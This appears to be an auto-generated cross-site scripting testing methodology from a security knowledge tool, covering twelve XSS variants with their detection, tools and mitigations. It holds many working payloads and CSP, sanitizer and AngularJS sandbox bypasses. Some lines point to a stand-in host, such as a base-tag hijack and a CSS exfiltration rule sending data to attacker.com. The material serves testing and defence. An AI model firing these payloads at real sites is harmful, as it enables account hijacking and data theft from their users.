# Methodology — Cross-Site Scripting

> Derived from 12 verified items. Regenerate with `python -m wks.methodgen --class xss --apply`. Do not hand-edit: this file is a projection of the evidence, and edits are lost on the next cycle.

**Surface.** Attacker-controlled data reaches a script execution context in another user's browser without neutralisation.

**References.** CWE-79 · A03:2021

## Preconditions

_No verified prerequisite items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Reconnaissance signals

_No verified signal items yet._ Derived from evidence only, so this section is empty rather than plausible.


## 1. Test sequence

_Concrete mutations to try. Each is written to be executable, not to be a description of the vulnerability._

**Reflected XSS: user input reflected in response without proper output encoding allows script execution in victim browser**

Reflected XSS (Non-persistent XSS) occurs when user-supplied input is immediately returned in the HTTP response without proper output encoding. The malicious script executes when a victim clicks a crafted link. Attack vectors: (1) Search parameters: ?q=<script>alert(1)</script>; (2) Error messages: ?id=1<script>alert(1)</script> reflected in error; (3) URL path: /search/<script>alert(1)</script>; (4) Referer header reflected in response; (5) POST body reflected in JSON/XML/HTML response. Bypass techniques: (1) Event handlers: <img src=x onerror=alert(1)>; (2) javascript: URIs: <a href=javascript:alert(1)>; (3) Encoding: <script>alert&#40;1&#41;</script>; (4) Case variation: <ScRiPt>alert(1)</ScRiPt>; (5) SVG/onload: <svg onload=alert(1)>; (6) CSS injection: <style>@import'javascript:alert(1)';</style>. Detection: test all input parameters with XSS payloads, check response Content-Type, verify output encoding context (HTML, JS, CSS, URL). Tools: dalfox, XSStrike, nuclei XSS templates, burp suite. Mitigation: Context-aware output encoding (HTML entity, JS escape, CSS escape, URL encode), CSP with strict directives, HttpOnly cookies, SameSite cookies, X-Frame-Options.

- *Disproof:* Context-aware output encoding, CSP with strict directives, HttpOnly/SameSite cookies, X-Frame-Options
- *Evidence:* high_confidence — [cwe-79](local://cwe-79); [mitre-t1059-007](local://mitre-t1059-007); [owasp-xss](local://owasp-xss)

**CSP Bypass techniques: JSONP, AngularJS, nonce leakage, CDN, unsafe-inline, unsafe-eval, strict-dynamic**

Content Security Policy bypasses allow XSS even when CSP is deployed. Common bypasses: (1) JSONP endpoints: <script src=/api/jsonp?callback=alert(1)></script>; (2) AngularJS template injection: <script src=/angular.js></script><div ng-app>{{constructor.constructor('alert(1)')()}}</div>; (3) Nonce leakage: nonce reflected in response body or logs; (4) CDN libraries: unsafe CDN hosts allowing script execution; (5) 'unsafe-inline' in script-src; (6) 'unsafe-eval' enabling eval/Function; (7) strict-dynamic with trusted CDN; (8) Base-uri bypass: <base href=//attacker.com/>; (9) CSP report-uri open redirect; (10) Service worker bypass. Detection: CSP evaluator (csp-evaluator.withgoogle.com), test JSONP endpoints, check nonce handling, verify strict-dynamic chain. Tools: CSP Evaluator, csp-auditor, custom CSP bypass testing. Mitigation: Remove unsafe-inline/unsafe-eval, use nonce/hash for inline scripts, strict-dynamic with trusted scripts only, no JSONP, secure nonce generation, frame-ancestors, base-uri 'none'.

- *Disproof:* Remove unsafe-inline/unsafe-eval, nonce/hash for inline, strict-dynamic with trusted only, no JSONP, secure nonce
- *Evidence:* high_confidence — [csp-bypass](local://csp-bypass); [cve-2020-15958](local://cve-2020-15958); [google-csp-evaluator](local://google-csp-evaluator)

**Stored XSS: malicious script persisted in database/storage and executed when victims view affected pages**

Stored XSS (Persistent XSS) occurs when malicious input is saved to the database or file system and later rendered to other users without proper output encoding. Higher impact than reflected XSS as no user interaction with a crafted link is required. Attack vectors: (1) User profile fields: name, bio, avatar filename; (2) Comments/reviews: blog comments, product reviews; (3) Support tickets: description, attachment metadata; (4) CMS content: article body, page titles; (5) File upload metadata: EXIF data, PDF titles; (6) WebSocket/chat messages; (7) Log entries viewed in admin panel. Bypass techniques: (1) Polyglot payloads: "'><img src=x onerror=alert(1)>; (2) Mutation XSS: <svg><animate onbegin=alert(1)></svg>; (3) Template literal injection: ${alert(1)} in JS templates; (4) Second-order XSS: payload stored in one context, rendered in another; (5) DOM clobbering: <form id=x><input name=attributes> overwriting DOM properties. Detection: submit payloads to all writable fields, verify persistence, check all render contexts (HTML, PDF export, email, mobile app). Tools: dalfox (stored mode), XSStrike, custom automation. Mitigation: Input validation + output encoding (both), CSP with nonce/hash, sanitize HTML with DOMPurify, Content-Type: text/plain for user uploads, sanitize EXIF/metadata.

- *Disproof:* Input validation + output encoding, CSP with nonce/hash, DOMPurify sanitization, Content-Type text/plain for uploads
- *Evidence:* high_confidence — [cwe-79-stored](local://cwe-79-stored); [dompurify](local://dompurify); [mutation-xss](local://mutation-xss)

**Mutation XSS (mXSS): browser HTML parser behavior differences bypass string-based sanitizers**

Mutation XSS exploits discrepancies between how HTML parsers (browser) and sanitizers (string-based) interpret markup. The sanitizer sees safe HTML, but the browser parses it into a dangerous DOM. Attack vectors: (1) Namespace confusion: <svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>; (2) Misnested tags: <form><math><mtext></form><img src=x onerror=alert(1)>; (3) Template element: <template><img src=x onerror=alert(1)></template>; (4) NOSCRIPT in head: <head><noscript><img src=x onerror=alert(1)></noscript></head>; (5) SVG/MathML integration points. Affected sanitizers: DOMPurify < 3.0 (bypassed via mXSS), sanitize-html, HTML Purifier. Detection: test mXSS payloads against all sanitizers, verify round-trip parse/serialize. Tools: mXSS payload collections, custom parser differential testing. Mitigation: Use parser-aware sanitizers (DOMPurify >= 3.0 with RETURN_TRUSTED_TYPE), Trusted Types API, avoid innerHTML entirely, use safe DOM APIs.

- *Disproof:* Parser-aware sanitizers (DOMPurify 3.0+), Trusted Types API, avoid innerHTML, safe DOM APIs
- *Evidence:* high_confidence — [cure53-mxss](local://cure53-mxss); [dompurify-mxss](local://dompurify-mxss); [html-parser-spec](local://html-parser-spec)

**DOM XSS: client-side JavaScript reads attacker-controlled data and passes it to dangerous sinks (location.href, innerHTML, eval) without sanitization**

DOM-based XSS occurs entirely in the browser when JavaScript reads attacker-controllable sources (location.hash, location.search, document.referrer, window.name, postMessage, localStorage) and passes them to dangerous sinks without proper sanitization. Attack vectors: (1) location.hash sink: window.location.href = location.hash; (2) innerHTML sink: element.innerHTML = userInput; (3) document.write sink: document.write(location.search); (4) eval/Function sink: eval(userInput); (5) jQuery sink: $(selector).html(userInput); (6) AngularJS sink: $scope.$eval(userInput); (7) React dangerouslySetInnerHTML. Bypass techniques: (1) Hash fragment (#) not sent to server, bypassing server-side WAF; (2) postMessage from attacker-controlled iframe; (3) Prototype pollution leading to sink control; (4) CSP bypass via JSONP endpoints; (5) AngularJS sandbox escape (legacy). Detection: static analysis (SAST) for source-sink patterns, dynamic analysis with DOM XSS scanners, manual code review of JS frameworks. Tools: domxssscanner, retire.js, ESLint security plugins, burp suite DOM analyzer. Mitigation: Use safe sinks (textContent, setAttribute), sanitize with DOMPurify before dangerous sinks, CSP with strict directives, avoid eval/Function, use trusted types API.

- *Disproof:* Safe sinks (textContent), DOMPurify before dangerous sinks, CSP, Trusted Types API, avoid eval
- *Evidence:* high_confidence — [cwe-79-dom](local://cwe-79-dom); [google-csp-bypass](local://google-csp-bypass); [owasp-dom-xss](local://owasp-dom-xss)

**SVG-based XSS: malicious SVG files uploaded as images execute scripts when viewed directly or embedded**

SVG files can contain JavaScript that executes when the SVG is viewed directly or embedded via <img>, <iframe>, <object>, <embed>. Attack vectors: (1) <svg onload=alert(1)>; (2) <svg><script>alert(1)</script></svg>; (3) <svg><animate onbegin=alert(1)></svg>; (4) <svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>; (5) SVG in <img> tag: <img src=malicious.svg> (executes in some browsers/contexts); (6) SVG as CSS background: background-image: url(malicious.svg); (7) SVG favicon. Bypass techniques: (1) MIME type confusion: upload SVG as .png/.jpg with image/svg+xml Content-Type; (2) Polyglot files: valid image + valid SVG; (3) XML namespace manipulation. Detection: test SVG upload in all file upload functions, verify Content-Type enforcement, test direct SVG access. Tools: SVG XSS payloads, upload testing scripts. Mitigation: Serve user uploads with Content-Type: image/svg+xml only for trusted SVGs, sanitize SVG with DOMPurify (SVG mode), serve uploads from separate domain, Content-Disposition: attachment, CSP img-src 'self' data:.

- *Disproof:* Content-Type enforcement, DOMPurify SVG sanitization, separate upload domain, Content-Disposition attachment, CSP img-src
- *Evidence:* high_confidence — [content-disposition](local://content-disposition); [cve-2019-5422](local://cve-2019-5422); [dompurify-svg](local://dompurify-svg)

**WebSocket XSS: unvalidated WebSocket messages passed to dangerous sinks enable XSS**

WebSocket XSS occurs when server-sent WebSocket messages contain attacker-controlled data that reaches dangerous sinks in client-side JavaScript. Attack vectors: (1) Chat messages: websocket.onmessage = (e) => { element.innerHTML = e.data }; (2) Notifications: eval(wsMessage); (3) Real-time updates: $(selector).html(wsData); (4) Collaborative editing: editor.setContent(wsMessage). Bypass techniques: (1) Server-side stored XSS reflected via WebSocket; (2) WebSocket hijacking (CSRF on WebSocket handshake); (3) Cross-site WebSocket hijacking (CSWSH). Detection: test WebSocket message handling with XSS payloads, verify origin validation on handshake, check message sanitization. Tools: websocat, custom WebSocket fuzzing. Mitigation: Validate Origin header on WebSocket handshake, sanitize all WebSocket message data before sinks, use secure WebSocket (wss://), implement message schema validation.

- *Disproof:* Validate Origin on handshake, sanitize WebSocket messages, wss://, message schema validation
- *Evidence:* high_confidence — [cswsh](local://cswsh); [portswigger-websocket](local://portswigger-websocket); [rfc6455](local://rfc6455)

**PDF-based XSS: malicious PDF files with embedded JavaScript execute in browser PDF viewers**

PDF files can contain JavaScript that executes when opened in browser PDF viewers (PDF.js, Chrome PDF viewer, Adobe Reader plugin). Attack vectors: (1) /JavaScript action in PDF names dictionary; (2) /OpenAction with /JavaScript; (3) /Launch action executing commands; (4) Embedded files with malicious content; (5) PDF form field JavaScript; (6) XFA forms (deprecated but still parsed). Bypass techniques: (1) Obfuscated JavaScript in PDF streams; (2) Incremental updates hiding malicious content; (3) Polyglot PDF/HTML files. Detection: test PDF upload with JavaScript payloads, verify PDF.js sanitization, check viewer behavior. Tools: PDF XSS payloads (make_pdf_js.py), custom PDF generation. Mitigation: Serve PDFs with Content-Disposition: attachment, Content-Type: application/pdf, X-Content-Type-Options: nosniff, CSP object-src 'none', use PDF.js with sanitization, convert to safe format (image).

- *Disproof:* Content-Disposition attachment, nosniff, CSP object-src none, PDF.js sanitization, convert to image
- *Evidence:* high_confidence — [cve-2019-8641](local://cve-2019-8641); [pdf-javascript](local://pdf-javascript); [pdfjs-security](local://pdfjs-security)

**postMessage XSS: cross-origin messaging without origin validation allows attacker-controlled data into sinks**

postMessage XSS occurs when a page accepts messages from any origin (event.origin not validated) and passes message data to dangerous sinks. Attack vectors: (1) Parent/iframe communication: window.addEventListener('message', handler) without origin check; (2) window.opener.postMessage() from popup; (3) BroadcastChannel without origin validation; (4) Service worker message handlers; (5) Chrome extension messaging. Dangerous sinks: eval(message.data), innerHTML = message.data, location.href = message.data, Function(message.data)(). Bypass techniques: (1) Origin spoofing not possible (browser enforces), but wildcard '*' acceptance is the flaw; (2) Subdomain takeover on allowed origin; (3) Compromised allowed origin. Detection: grep for addEventListener('message') without origin check, test postMessage from attacker domain. Tools: postMessage testing scripts, static analysis. Mitigation: Always validate event.origin against allowlist, use structured message format with type field, avoid dangerous sinks, use MessageChannel for same-origin.

- *Disproof:* Validate event.origin against allowlist, structured message format, avoid dangerous sinks, MessageChannel
- *Evidence:* high_confidence — [cwe-346](local://cwe-346); [google-postmessage](local://google-postmessage); [mdn-postmessage](local://mdn-postmessage)

**Prototype Pollution to XSS: polluting Object.prototype enables gadget chains leading to DOM XSS**

Prototype pollution allows attackers to add/modify properties on Object.prototype, affecting all JavaScript objects. When combined with gadget chains in popular libraries, it leads to DOM XSS. Attack vectors: (1) jQuery: $.extend(true, {}, JSON.parse('{"__proto__":{"xss":"<img src=x onerror=alert(1)>"}}')); (2) Lodash: _.merge({}, JSON.parse('{"__proto__":{"src":"x","onerror":"alert(1)"}}')); (3) Merge/clone libraries: merge({}, maliciousObject); (4) URLSearchParams pollution: ?__proto__[xss]=<img src=x onerror=alert(1)>; (5) JSON.parse reviver pollution. Gadget chains: (1) jQuery html() with polluted prototype; (2) AngularJS $interpolate; (3) Handlebars compile; (4) InnerHTML assignment with polluted attributes. Detection: test __proto__/constructor/prototype pollution in all JSON merge operations, check for gadget chains in dependencies. Tools: prototype pollution scanner, npm audit, custom gadget detection. Mitigation: Object.freeze(Object.prototype), use Map instead of plain objects, validate JSON schemas, avoid recursive merge with user input, use --no-proto flag in Node.js.

- *Disproof:* Object.freeze(Object.prototype), Map instead of objects, validate JSON schemas, avoid recursive merge, Node.js --no-proto
- *Evidence:* high_confidence — [cve-2021-23337](local://cve-2021-23337); [lodash-proto-pollution](local://lodash-proto-pollution); [node-no-proto](local://node-no-proto)

**AngularJS Sandbox Escape: template injection in AngularJS 1.x leads to XSS despite sandbox**

AngularJS 1.x sandbox escapes allow template injection to achieve XSS despite the expression sandbox. The sandbox restricts access to dangerous objects (window, document, Function, constructor) but has been bypassed in all versions. Attack vectors: (1) {{constructor.constructor('alert(1)')()}}; (2) {{a=toString().constructor.prototype;a.charAt=a.trim;$eval('a,alert(1),a')}}; (3) {{'a'.constructor.prototype.charAt='a'.trim;$eval('a,alert(1),a')}}; (4) OrderBy filter: {{[].filter.constructor('alert(1)')()}}; (5) CSP bypass via $sanitize. Affected versions: All AngularJS 1.x (1.0.0 - 1.8.2). Detection: test AngularJS expressions in user input reflected in ng-bind, {{}}, ng-include. Tools: angularjs-sandbox-escape payloads, custom fuzzing. Mitigation: Upgrade to Angular 2+, CSP with strict directives, avoid user input in AngularJS templates, use $sanitize with strict policy.

- *Disproof:* Upgrade to Angular 2+, CSP, avoid user input in AngularJS templates, strict $sanitize
- *Evidence:* high_confidence — [angularjs-eol](local://angularjs-eol); [angularjs-sandbox](local://angularjs-sandbox); [cve-2019-10768](local://cve-2019-10768)

**CSS Injection leading to XSS: attacker-controlled CSS enables script execution via expression(), @import, or CSS exfiltration**

CSS injection occurs when user input is reflected in CSS context without proper escaping. While not direct script execution in modern browsers, it enables data exfiltration and limited XSS in legacy browsers. Attack vectors: (1) CSS expression() (IE7-10): width: expression(alert(1)); (2) @import: @import url('javascript:alert(1)'); (3) CSS exfiltration: input[value^='a'] { background: url(//attacker.com/log?a) }; (4) HTML injection via CSS: </style><script>alert(1)</script>; (5) CSS variables: --x: url(javascript:alert(1)); (6) @keyframes animation: @keyframes x { to { background: url(javascript:alert(1)) } }. Bypass techniques: (1) Breaking out of attribute: "};alert(1);//; (2) Encoding: \61\6c\65\72\74\28\31\29; (3) Unicode escapes. Detection: test CSS injection in style attributes, <style> blocks, linked stylesheets. Tools: custom CSS injection fuzzing. Mitigation: Escape CSS context (backslash-escape special chars), CSP style-src 'self', disallow user input in CSS, validate CSS with strict allowlist.

- *Disproof:* CSS context escaping, CSP style-src 'self', disallow user CSS input, validate with allowlist
- *Evidence:* high_confidence — [csp-style-src](local://csp-style-src); [css-exfiltration](local://css-exfiltration); [cwe-79-css](local://cwe-79-css)

## Validation

_No verified validation items yet._ Derived from evidence only, so this section is empty rather than plausible.


## False-positive rejection

_No verified fp_rule items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Known bypasses

_No verified bypass items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Chaining

_No verified chain_link items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Impact

_No verified impact items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Coverage gap

These stages have no verified evidence and are therefore absent above: Preconditions, Reconnaissance signals, Validation, False-positive rejection, Known bypasses, Chaining, Impact.
A procedure with a missing validation stage is not safe to act on — it produces findings rather than proofs.

---

*Generated from the evidence base. Where this file and the database disagree, the database is correct.*
